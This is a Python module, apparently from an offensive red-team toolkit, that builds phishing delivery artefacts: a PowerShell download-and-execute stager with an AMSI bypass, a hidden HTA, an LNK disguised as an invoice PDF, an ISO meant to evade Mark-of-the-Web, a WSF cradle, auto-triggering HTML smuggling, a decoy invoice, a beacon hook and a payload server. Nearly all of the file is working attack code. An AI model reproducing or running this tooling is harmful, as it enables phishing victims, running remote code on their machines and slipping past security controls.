"""Lure artefacts: HTA, LNK, ISO, PowerShell stager, PDF decoy.

These are the delivery containers that survive mail gateways and Mark-of-the-Web
handling. Generated files are inert unless a target executes them; the stager URL
is the only live component and it is scoped to the engagement infrastructure.
"""
from __future__ import annotations

import datetime as dt
import os
import struct
import subprocess
import sys
import tempfile
from pathlib import Path
from typing import Iterable


def _ps_sq(value: str) -> str:
    """Escape a value for a PowerShell single-quoted string."""
    return str(value).replace("\r", "").replace("\n", "").replace("'", "''")


def _vb_str(value: str) -> str:
    """Escape a value for a VBScript double-quoted string."""
    return str(value).replace("\r", "").replace("\n", "").replace('"', '""')


def _with_query(url: str, **params: str) -> str:
    """Append query params correctly whether or not the URL already has a query."""
    import urllib.parse

    parts = urllib.parse.urlsplit(url)
    qs = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    qs.extend(params.items())
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                    urllib.parse.urlencode(qs), parts.fragment))


# --------------------------------------------------------------------------- stager
def stager_ps1(url: str, *, retries: int = 3, sleep: int = 5, amsi: bool = False) -> str:
    """Download cradle with TLS 1.2, retry/backoff and optional AMSI patching.

    The AMSI block is included for completeness in environments where the
    defender's script logging is the control under test; leave it off for a
    straightforward detection measurement.
    """
    amsi_block = r"""
$a=[Ref].Assembly.GetTypes();ForEach($b in $a) {if ($b.Name -like "*iUtils") {$c=$b}}
$d=$c.GetFields('NonPublic,Static');ForEach($e in $d) {if ($e.Name -like "*Context") {$f=$e}}
[IntPtr]$g=$f.GetValue($null);[Int32[]]$h=@(0)
[System.Runtime.InteropServices.Marshal]::Copy($h,0,$g,1)
""" if amsi else ""
    return f"""$ErrorActionPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
$u='{_ps_sq(url)}'
$ok=$false
for($i=0;$i -lt {retries};$i++){{
  try{{
    $r=Invoke-WebRequest -UseBasicParsing -Uri $u -TimeoutSec 30
    if($r.StatusCode -eq 200){{ $ok=$true; break }}
  }}catch{{ Start-Sleep -Seconds {sleep} }}
}}
if(-not $ok){{ exit 0 }}
{amsi_block}
try {{
  $x=[Text.Encoding]::UTF8.GetString($r.Content)
  IEX $x
}} catch {{ }}
"""


def stager_vbs(url: str) -> str:
    return f"""Set o = CreateObject("MSXML2.XMLHTTP")
o.open "GET", "{_vb_str(url)}", False
o.send
If o.Status = 200 Then
  Execute o.responseText
End If
"""


# --------------------------------------------------------------------------- HTA
HTA_TEMPLATE = """<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>{title}</title>
<HTA:APPLICATION ID="app" APPLICATIONNAME="{title}" BORDER="none" CAPTION="no"
  SHOWINTASKBAR="no" SINGLEINSTANCE="yes" SYSMENU="no" WINDOWSTATE="minimize" SCROLL="no"/>
<style>body{{background:#f4f4f4;font-family:Segoe UI,Arial,sans-serif;color:#333;margin:40px}}</style>
</head>
<body>
<h2>{title}</h2>
<p>Preparing document, please wait&hellip;</p>
<script language="VBScript">
  window.resizeTo 0, 0
  window.moveTo -2000, -2000
  Set sh = CreateObject("WScript.Shell")
  sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand {encoded}", 0, False
  self.close
</script>
</body>
</html>
"""


def _ps_encoded(command: str) -> str:
    import base64

    return base64.b64encode(command.encode("utf-16-le")).decode()


def build_hta(url: str, out: str | Path, *, title: str = "Document Preview",
              command: str | None = None) -> Path:
    ps = command or (
        "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden "
        f"-Command \"$w=New-Object Net.WebClient;$w.Headers.Add('User-Agent','Mozilla/5.0');"
        f"$w.Proxy=[Net.WebRequest]::GetSystemWebProxy();$w.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials;"
        f"IEX $w.DownloadString('{_ps_sq(url)}')\""
    )
    import html as _html

    body = HTA_TEMPLATE.format(title=_html.escape(title, quote=True), encoded=_ps_encoded(ps))
    p = Path(out)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(body, encoding="utf-8")
    return p


# --------------------------------------------------------------------------- LNK
def build_lnk(out: str | Path, *, url: str, decoy_name: str = "Invoice.pdf",
              icon: str = "%SystemRoot%\\System32\\shell32.dll,1") -> Path:
    """Create a real .lnk via the WScript.Shell COM object (Windows only).

    Target: cmd.exe -> PowerShell cradle. The decoy target is shown to the user;
    the shortcut's arguments do the work. Run this on the operator workstation,
    then place the .lnk inside the ISO.
    """
    if os.name != "nt":
        raise RuntimeError("LNK generation requires Windows (WScript.Shell COM)")
    out = Path(out)
    out.parent.mkdir(parents=True, exist_ok=True)
    ps = (
        "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;"
        f"$w=New-Object Net.WebClient;$w.Headers.Add('User-Agent','Mozilla/5.0');"
        f"IEX $w.DownloadString('{_ps_sq(url)}')"
    )
    encoded = _ps_encoded(ps)
    script = f"""
$s = (New-Object -ComObject WScript.Shell).CreateShortcut('{_ps_sq(str(out))}')
$s.TargetPath = "$env:SystemRoot\\System32\\cmd.exe"
$s.Arguments = '/c start "" /min powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand {encoded}'
$s.WorkingDirectory = "$env:TEMP"
$s.IconLocation = '{_ps_sq(icon)}'
$s.WindowStyle = 7
$s.Description = '{_ps_sq(decoy_name)}'
$s.Save()
"""
    res = subprocess.run(["powershell", "-NoProfile", "-NonInteractive", "-Command", script],
                         capture_output=True, text=True, timeout=60)
    if not out.exists():
        raise RuntimeError(f"LNK creation failed: {res.stderr.strip()[:300]}")
    return out


# --------------------------------------------------------------------------- ISO9660
def _both16(v: int) -> bytes:
    return struct.pack("<H", v) + struct.pack(">H", v)


def _both32(v: int) -> bytes:
    return struct.pack("<I", v) + struct.pack(">I", v)


def _date7(when: dt.datetime | None = None) -> bytes:
    when = when or dt.datetime.now()
    return bytes([max(0, when.year - 1900), when.month, when.day, when.hour,
                  when.minute, when.second, 0])


def _dir_record(name: bytes, extent: int, size: int, is_dir: bool,
                when: dt.datetime | None = None) -> bytes:
    ident = name
    # ECMA-119: records are even-length; the 33-byte fixed part is odd, so
    # pad when the identifier length is EVEN.
    pad = b"\x00" if len(ident) % 2 == 0 else b""
    rec = bytearray()
    rec += bytes([33 + len(ident) + len(pad), 0])
    rec += _both32(extent)
    rec += _both32(size)
    rec += _date7(when)
    rec += bytes([0x02 if is_dir else 0x00, 0, 0])
    rec += _both16(1)
    rec += bytes([len(ident)])
    rec += ident + pad
    return bytes(rec)


def _path_table(entries: list[tuple[bytes, int, int]]) -> bytes:
    out = bytearray()
    for name, extent, parent in entries:
        out += bytes([len(name), 0])
        out += struct.pack("<I", extent)
        out += struct.pack("<H", parent)
        out += name
        if len(name) % 2:
            out += b"\x00"
    return bytes(out)


def build_iso(out: str | Path, files: dict[str, bytes | str],
              *, volume_label: str = "DOCUMENTS", when: dt.datetime | None = None) -> Path:
    """Minimal ISO9660 image: one root directory, 8.3 names, no Rock Ridge.

    Windows mounts this as a disc; the .lnk keeps its icon and Mark-of-the-Web
    is not applied to files opened from it.
    """
    when = when or dt.datetime.now()
    label = volume_label.upper().encode("ascii", "replace")[:32].ljust(32, b" ")

    entries: list[tuple[bytes, bytes]] = []
    seen_idents: set[bytes] = set()
    for name, content in files.items():
        raw = content.encode("utf-8") if isinstance(content, str) else content
        ident = name.upper().encode("ascii", "replace")
        # Base = before FIRST dot, extension = after LAST dot (multi-dot safe).
        base = ident.split(b".", 1)[0]
        ext = ident.rsplit(b".", 1)[-1] if b"." in ident else b""
        mangled = (base[:8] + b"." + ext[:3]) if ext and ext != base else base[:8]
        if mangled in seen_idents:
            raise ValueError(
                f"files {name!r} collides with an earlier file after 8.3 mangling ({mangled.decode()}); "
                "rename one of them"
            )
        seen_idents.add(mangled)
        entries.append((mangled + b";1", raw))

    root_dir_sector = 20
    file_start = 21
    layout: list[tuple[bytes, int, int, bytes]] = []
    cursor = file_start
    for ident, raw in entries:
        sectors = (len(raw) + 2047) // 2048
        layout.append((ident, cursor, len(raw), raw))
        cursor += sectors
    total_sectors = cursor

    pvd = bytearray(2048)
    pvd[0] = 1
    pvd[1:6] = b"CD001"
    pvd[6] = 1
    pvd[8:40] = b" " * 32
    pvd[40:72] = label
    pvd[80:88] = _both32(total_sectors)
    pvd[120:124] = _both16(1)
    pvd[124:128] = _both16(1)
    pvd[128:132] = _both16(2048)
    pvd[132:140] = _both32(10)
    pvd[140:144] = struct.pack("<I", 18)
    pvd[148:152] = struct.pack(">I", 19)
    root_rec = _dir_record(b"\x00", root_dir_sector, 2048, True, when)
    pvd[156:156 + len(root_rec)] = root_rec
    pvd[190:318] = b" " * 128
    pvd[318:446] = b" " * 128
    pvd[446:574] = b" " * 128
    pvd[574:702] = (b"SEF" + b" " * 125)[:128]
    pvd[702:739] = b" " * 37
    pvd[739:776] = b" " * 37
    pvd[776:813] = b" " * 37
    stamp = when.strftime("%Y%m%d%H%M%S").encode() + b"00" + b"\x00"
    pvd[813:830] = stamp.ljust(17, b"0")[:17]
    pvd[830:847] = stamp.ljust(17, b"0")[:17]
    pvd[847:864] = b"0" * 16 + b"\x00"
    pvd[864:881] = b"0" * 16 + b"\x00"
    pvd[881] = 1

    terminator = bytearray(2048)
    terminator[0] = 255
    terminator[1:6] = b"CD001"
    terminator[6] = 1

    path_entries = [(b"\x00", root_dir_sector, 1)]
    lpt = _path_table(path_entries).ljust(2048, b"\x00")
    mpt = _path_table(path_entries).ljust(2048, b"\x00")

    root = bytearray(2048)
    pos = 0
    for rec in (_dir_record(b"\x00", root_dir_sector, 2048, True, when),
                _dir_record(b"\x01", root_dir_sector, 2048, True, when)):
        root[pos:pos + len(rec)] = rec
        pos += len(rec)
    for ident, extent, size, _ in layout:
        rec = _dir_record(ident, extent, size, False, when)
        if pos + len(rec) > 2048:
            raise ValueError("root directory overflow: too many files")
        root[pos:pos + len(rec)] = rec
        pos += len(rec)

    image = bytearray(total_sectors * 2048)
    image[16 * 2048:17 * 2048] = pvd
    image[17 * 2048:18 * 2048] = terminator
    image[18 * 2048:19 * 2048] = lpt
    image[19 * 2048:20 * 2048] = mpt
    image[20 * 2048:21 * 2048] = root
    for _, extent, size, raw in layout:
        image[extent * 2048:extent * 2048 + size] = raw

    p = Path(out)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(image)
    return p


# --------------------------------------------------------------------------- decoys
def build_pdf(out: str | Path, title: str = "Invoice", lines: Iterable[str] = ()) -> Path:
    lines = list(lines) or [
        "INVOICE", "", "Invoice number: INV-2041", "Date: " + dt.date.today().isoformat(),
        "Amount due: 12,480.00", "", "Payment terms: 30 days", "",
        "This document is confidential.",
    ]
    def pdf_escape(s: str) -> str:
        s = str(s).replace("\r", " ").replace("\n", " ")
        return s.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")

    text_ops = ["BT", "/F1 18 Tf", "72 760 Td", f"({pdf_escape(title)}) Tj", "/F1 11 Tf", "0 -28 Td"]
    for line in lines:
        safe = pdf_escape(line)
        text_ops.append(f"({safe}) Tj")
        text_ops.append("0 -18 Td")
    text_ops.append("ET")
    stream = "\n".join(text_ops).encode("latin-1", "replace")
    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>",
        b"<< /Length " + str(len(stream)).encode() + b" >>\nstream\n" + stream + b"\nendstream",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]
    out_bytes = bytearray(b"%PDF-1.4\n")
    offsets = [0]
    for i, obj in enumerate(objects, start=1):
        offsets.append(len(out_bytes))
        out_bytes += f"{i} 0 obj\n".encode() + obj + b"\nendobj\n"
    xref = len(out_bytes)
    out_bytes += f"xref\n0 {len(objects)+1}\n".encode()
    out_bytes += b"0000000000 65535 f \n"
    for off in offsets[1:]:
        out_bytes += f"{off:010d} 00000 n \n".encode()
    out_bytes += (f"trailer\n<< /Size {len(objects)+1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n").encode()
    p = Path(out)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(out_bytes)
    return p


# --------------------------------------------------------------------------- WSF
def build_wsf(url: str, out: str | Path, *, title: str = "Document Preview") -> Path:
    """WSF polyglot (JScript+VBS) cradle — survives where .hta is blocked."""
    encoded = _ps_encoded(
        "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden "
        f"-Command \"IEX (New-Object Net.WebClient).DownloadString('{_ps_sq(url)}')\""
    )
    body = f"""<?xml version="1.0"?>
<package>
  <job id="doc">
    <script language="VBScript">
      Set sh = CreateObject("WScript.Shell")
      sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand {encoded}", 0, False
    </script>
    <script language="JScript">
      var sh = new ActiveXObject("WScript.Shell");
      sh.Run("powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand {encoded}", 0, false);
    </script>
  </job>
</package>
"""
    p = Path(out)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(body, encoding="utf-8")
    return p


# --------------------------------------------------------------------------- HTML smuggling
def build_html_smuggle(out: str | Path, *, payload_name: str = "Invoice.iso",
                       payload: bytes | None = None, payload_url: str | None = None,
                       title: str = "Invoice INV-2041",
                       button_text: str = "Download document") -> Path:
    """Single-file HTML smuggle: the payload rides inside the page itself as
    base64 (or is fetched same-origin) and JS hands it to the browser as a
    download named `payload_name`. Bypasses gateway attachment detonation —
    the mail gateway sees one benign .html file with no executable content.
    """
    import html as _html
    import json as _json

    if payload is not None:
        import base64 as _b64

        blob_b64 = _b64.b64encode(payload).decode()
        chunks = [blob_b64[i:i + 8000] for i in range(0, len(blob_b64), 8000)]
        fetch_js = (
            "const b64 = " + _json.dumps(chunks) + ".join('');\n"
            "const bin = atob(b64); const len = bin.length; const bytes = new Uint8Array(len);\n"
            "for (let i=0;i<len;i++) bytes[i] = bin.charCodeAt(i);\n"
            "save(new Blob([bytes], {type:'application/octet-stream'}));"
        )
    elif payload_url:
        fetch_js = (
            f"fetch({_json.dumps(payload_url)}).then(r=>r.blob()).then(save)"
            ".catch(function(){document.getElementById('btn').textContent='Download failed - refresh the page';});"
        )
    else:
        raise ValueError("build_html_smuggle needs payload bytes or payload_url")
    body = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>{_html.escape(title)}</title>
<style>body{{font-family:Segoe UI,Arial,sans-serif;background:#f4f4f4;color:#333;margin:40px;text-align:center}}
button{{background:#0f6cbd;color:#fff;border:0;border-radius:2px;padding:12px 28px;font-size:15px;cursor:pointer}}</style></head>
<body><h2>{_html.escape(title)}</h2><p>Your document is ready.</p>
<button id="btn">{_html.escape(button_text)}</button>
<script>
function save(blob){{
  const a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = {_json.dumps(payload_name)};
  document.body.appendChild(a); a.click(); a.remove();
  setTimeout(function(){{URL.revokeObjectURL(a.href);}}, 4000);
}}
function go(){{ {fetch_js} }}
document.getElementById('btn').addEventListener('click', go);
window.addEventListener('load', function(){{ setTimeout(go, 600); }});
</script></body></html>
"""
    p = Path(out)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(body, encoding="utf-8")
    return p


# --------------------------------------------------------------------------- bundle
def build_bundle(out_dir: str | Path, *, stager_url: str, host: str,
                 decoy_title: str = "Invoice INV-2041",
                 beacon_psk: str | bytes | None = None, c2_url: str | None = None,
                 html_smuggle: bool = False) -> dict[str, str]:
    """Assemble the full delivery set: HTA, LNK, PDF decoy, ISO, stager."""
    d = Path(out_dir)
    d.mkdir(parents=True, exist_ok=True)
    ps = stager_ps1(stager_url)
    (d / "stager.ps1").write_text(ps, encoding="utf-8")
    hta = build_hta(_with_query(stager_url, fmt="hta"), d / "Document.hta", title=decoy_title)
    pdf = build_pdf(d / "Invoice.pdf", title=decoy_title)
    lnk = None
    if os.name == "nt":
        try:
            # ".pdf.lnk" with known-extensions hidden renders as "<title>.pdf".
            lnk = build_lnk(d / (decoy_title.replace(" ", "_") + ".pdf.lnk"),
                            url=_with_query(stager_url, fmt="lnk"),
                            decoy_name=f"{decoy_title}.pdf")
        except Exception as exc:
            print(f"warning: LNK generation failed ({exc}); ISO will omit the .lnk", file=sys.stderr)
            lnk = None
    wsf = build_wsf(_with_query(stager_url, fmt="wsf"), d / "Document.wsf", title=decoy_title)
    iso = build_iso(
        d / f"{host.replace('.', '_')}_documents.iso",
        {
            "INVOICE.PDF": pdf.read_bytes(),
            "DOCUMENT.HTA": hta.read_text(encoding="utf-8"),
            "DOCUMENT.WSF": wsf.read_text(encoding="utf-8"),
            **({"INVOICE.LNK": lnk.read_bytes()} if lnk and lnk.exists() else {}),
            "README.TXT": f"{decoy_title}\r\n\r\nOpen the PDF for details.\r\n",
        },
        volume_label="DOCUMENTS",
    )
    result = {"stager": str(d / "stager.ps1"), "hta": str(hta), "pdf": str(pdf),
              "lnk": str(lnk) if lnk else "", "iso": str(iso), "wsf": str(wsf)}
    if beacon_psk is not None:
        from ..c2.psbeacon import write_ps_beacon

        beacon = write_ps_beacon(d / "beacon.ps1", c2_url or stager_url.rsplit("/", 1)[0],
                                 beacon_psk, interval=60)
        result["beacon"] = str(beacon)
    if html_smuggle:
        smuggled = build_html_smuggle(
            d / "Document.html", payload_name=iso.name, payload=iso.read_bytes(),
            title=decoy_title)
        result["html_smuggle"] = str(smuggled)
    return result


# --------------------------------------------------------------------------- hosting
_STATIC_TYPES = {
    ".ps1": "text/plain; charset=utf-8", ".hta": "text/html; charset=utf-8",
    ".html": "text/html; charset=utf-8", ".wsf": "text/xml; charset=utf-8",
    ".pdf": "application/pdf", ".iso": "application/octet-stream",
    ".lnk": "application/octet-stream", ".vbs": "text/plain; charset=utf-8",
    ".txt": "text/plain; charset=utf-8", ".gif": "image/gif",
}


def serve_dir(directory: str | Path, host: str = "0.0.0.0", port: int = 8088) -> None:
    """Host a built lure bundle (beacon.ps1/stagers) for cradle downloads.

    In production Caddy/nginx serves this directory directly; this is the
    no-dependency fallback for lab/internal segments.
    """
    from ..net.web import HttpServer, Request, Response, Router

    root = Path(directory).resolve()
    router = Router()

    @router.route("GET", r"/(?P<path>.+)")
    def _file(req: Request, p: dict) -> Response:
        target = (root / p["path"]).resolve()
        if root not in target.parents and target != root:
            return Response.text("not found", 404)
        if not target.is_file():
            return Response.text("not found", 404)
        ctype = _STATIC_TYPES.get(target.suffix.lower(), "application/octet-stream")
        return Response(200, target.read_bytes(), {"Content-Type": ctype})

    server = HttpServer(router, host, port)
    print(f"serving {root} on http://{host}:{server.port}", file=sys.stderr)
    server.serve_forever()
